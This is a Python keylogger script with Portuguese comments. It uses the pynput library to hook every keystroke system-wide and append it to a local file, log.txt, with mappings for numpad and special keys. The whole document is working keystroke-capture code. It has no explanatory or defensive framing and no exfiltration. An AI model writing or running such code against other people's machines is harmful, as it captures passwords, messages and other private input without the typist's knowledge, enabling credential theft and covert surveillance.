from pynput import keyboard

IGNORAR = [keyboard.Key.shift, keyboard.Key.ctrl_l, keyboard.Key.alt_l]

# Mapeamento tanto pelo número vk quanto pelo texto "<96>"
NUMPAD_MAP = {
    96: "0", 97: "1", 98: "2", 99: "3", 100: "4",
    101: "5", 102: "6", 103: "7", 104: "8", 105: "9",
    106: "*", 107: "+", 109: "-", 110: ".", 111: "/",
    "<96>": "0", "<97>": "1", "<98>": "2", "<99>": "3", "<100>": "4",
    "<101>": "5", "<102>": "6", "<103>": "7", "<104>": "8", "<105>": "9",
    "<106>": "*", "<107>": "+", "<109>": "-", "<110>": ".", "<111>": "/"
}

def on_press(key):
    key_str = str(key)
    vk = getattr(key, 'vk', None)

    with open("log.txt", "a", encoding="utf-8") as f:
        # 1. Verifica se é tecla do Numpad (pelo código vk ou pelo texto "<97>")
        if vk in NUMPAD_MAP:
            f.write(NUMPAD_MAP[vk])
        elif key_str in NUMPAD_MAP:
            f.write(NUMPAD_MAP[key_str])
            
        # 2. Teclas normais imprimíveis (evita caracteres de controle como Ctrl+C / ETX)
        elif hasattr(key, 'char') and key.char is not None and key.char.isprintable():
            f.write(key.char)
            
        # 3. Demais teclas especiais
        else:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key == keyboard.Key.esc:
                f.write(" [ESC]")
            elif key in IGNORAR:
                pass
            else:
                f.write(f"[{key_str}]")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()